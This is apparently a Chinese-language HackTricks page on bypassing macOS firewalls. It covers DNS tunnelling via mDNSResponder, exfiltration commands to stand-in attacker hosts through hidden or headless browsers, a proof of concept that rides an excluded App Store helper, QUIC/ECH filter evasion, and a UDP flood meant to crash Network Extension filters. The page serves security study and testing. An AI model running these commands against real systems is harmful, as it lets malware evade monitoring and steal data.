# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>macOS 绕过防火墙

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>已发现的技术

以下技术已证实可在某些 macOS 防火墙应用中奏效。

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>滥用白名单名称

- 例如，将恶意软件命名为知名 macOS 进程的名称，如 **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>模拟点击

- 如果防火墙要求用户授予权限，就让恶意软件**点击“允许”**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**使用 Apple 签名的二进制文件**

- 例如 **`curl`**，还有 **`whois`** 等其他工具

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>知名 Apple 域名

防火墙可能会允许连接到 Apple 的知名域名，例如 **`apple.com`** 或 **`icloud.com`**。而 iCloud 可以用作 C2。

### <span class="translation-source-anchor" id="generic-bypass"></span>通用绕过方法

一些尝试绕过防火墙的思路

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>检查允许的流量

了解允许的流量有助于你识别可能已列入白名单的域名，以及哪些应用获准访问这些域名

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>滥用 DNS

在 macOS 上，进程**不会**直接与 DNS 服务器通信。名称解析通过 **XPC** 由 **`mDNSResponder`**（`/usr/sbin/mDNSResponder`）代理处理。它是一个由 Apple 签名的系统守护进程，因此机器上的每次查询都会以**来自 `mDNSResponder`** 的流量离开主机，而不是来自发起查询的进程。因此，防火墙通常会无条件信任该守护进程——拒绝它的请求会导致整个系统的名称解析失效。<sup>[[1]](#references)</sup>

因此，即使防火墙阻止了恶意软件自己的套接字，DNS 仍然是一个保持开放的通道：<sup>[[1]](#references)</sup>

1. 恶意软件尝试连接 `evil.com`。它**自己的**出站连接会经过防火墙检查，并被**阻止**。
2. 恶意软件转而通过 XPC 请求 `mDNSResponder` **解析** `evil.com`。
3. 防火墙检查生成的查询，发现发起方是受信任且由 Apple 签名的解析器，于是**予以放行**。
4. 查询到达 DNS 服务器——如果攻击者运行着 `evil.com` 的权威服务器，他们就能控制通信的两端。

由于攻击者拥有该区域，因此根本不需要建立“连接”：数据会藏在**查询标签**中传出（例如 `<encoded-chunk>.evil.com`），命令则通过**应答记录**（TXT、A、CNAME……）传回。这就是利用完全列入白名单的进程进行的经典 DNS 隧道传输。

任何非特权进程都可以直接驱动该守护进程，这是确认通路是否畅通的简便方法：

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>通过浏览器应用

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>通过进程注入

如果你能**向进程注入代码**，而该进程获准连接任意服务器，就可以绕过防火墙保护：


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>近期 macOS 防火墙绕过漏洞（2023–2025）

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>绕过网页内容过滤器（屏幕使用时间）——**CVE-2024-44206**
2024 年 7 月，Apple 修复了 Safari/WebKit 中的一个严重漏洞，该漏洞破坏了屏幕使用时间家长控制功能使用的系统级“网页内容过滤器”。
经过特殊构造的 URI（例如， 对“://”进行两次 URL 编码）不会被屏幕使用时间 ACL 识别，却会被 WebKit 接受，因此请求会未经筛选直接发出。因此，任何能够打开 URL 的进程（包括沙盒内运行或未签名的代码）都可以访问用户或 MDM 配置明确屏蔽的域名。<sup>[[2]](#references)</sup>

实测方法（未修补的系统）：

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>macOS 14 早期版本“Sonoma”中的数据包过滤器（PF）规则排序漏洞
在 macOS 14 的测试版周期中，Apple 在 **`pfctl`** 的用户空间封装层中引入了回归问题。
使用 `quick` 关键字添加的规则（许多 VPN 终止开关都会使用该关键字）会被悄然忽略，导致流量泄漏，即使 VPN/防火墙图形界面显示为*已阻止*也是如此。多家 VPN 供应商证实了该漏洞，并在 RC 2（版本号 23A344）中修复。<sup>[[6]](#references)</sup>

快速检查是否泄漏：

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>滥用 Apple 签名的辅助服务（旧版——macOS 11.2 之前）
在 macOS 11.2 之前，**`ContentFilterExclusionList`** 允许约 50 个 Apple 二进制程序（如 **`nsurlsessiond`** 和 App Store）绕过所有基于 Network Extension 框架实现的套接字过滤防火墙（LuLu、Little Snitch 等）。
恶意软件只需启动一个被排除的进程，或向其注入代码，就能利用已获准的套接字传输自己的流量。Apple 在 macOS 11.2 中彻底移除了排除列表，但对于无法升级的系统，这种技术仍然值得关注。<sup>[[3]](#references)</sup>

概念验证示例（11.2 之前）：

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>利用 QUIC/ECH 绕过网络扩展域名过滤器（macOS 12+）
NEFilter 数据包/数据提供程序会依据 TLS ClientHello 中的 SNI/ALPN 进行判断。借助 **基于 QUIC 的 HTTP/3（UDP/443）** 和 **加密客户端问候（ECH）**，SNI 会保持加密状态，NetExt 无法解析该流量，主机名规则往往会默认放行，因此恶意软件无需接触 DNS 就能访问被阻止的域名。<sup>[[5]](#references)</sup>

最简 PoC：

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

如果 QUIC/ECH 仍处于启用状态，这就是一条轻松绕过主机名过滤的途径。

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>macOS 15“Sequoia”网络扩展不稳定（2024–2025）
早期的 15.0/15.1 版本会导致第三方 **网络扩展**过滤器崩溃（LuLu、Little Snitch、Defender、SentinelOne 等）。过滤器重启时，macOS 会丢弃其流量规则，许多产品会默认放行。向过滤器灌入数千条短 UDP 流量（或强制使用 QUIC/ECH）可能会反复触发崩溃，并在图形界面仍显示防火墙正在运行时，为 C2 通信/数据外传留下可乘之机。<sup>[[4]](#references)</sup>

快速复现（安全的实验环境）：

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>现代 macOS 工具提示

1. 检查图形界面防火墙生成的当前 PF 规则：
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. 枚举已持有 *outgoing-network* 权限的二进制文件（可用于搭便车）：
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. 以编程方式使用 Objective-C/Swift 注册自己的网络扩展内容过滤器。  
   一个将数据包转发到本地套接字的最简无 root 概念验证，可在 Patrick Wardle 的 **LuLu** 源代码中找到。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [DEF CON 26 - Patrick Wardle - 防火墙攻防：打造与破解 macOS 防火墙](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Apple 网页内容过滤器绕过漏洞允许无限制访问被阻止的内容（CVE-2024-44206）- Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple 移除了允许应用绕过防火墙安全防护的 macOS 功能 - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [macOS Sequoia 更新后网络安全产品失灵 - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [使用网络保护功能，帮助阻止 macOS 连接到恶意网站 - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [macOS 14 Sonoma 防火墙漏洞已修复! - Mullvad VPN 博客](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
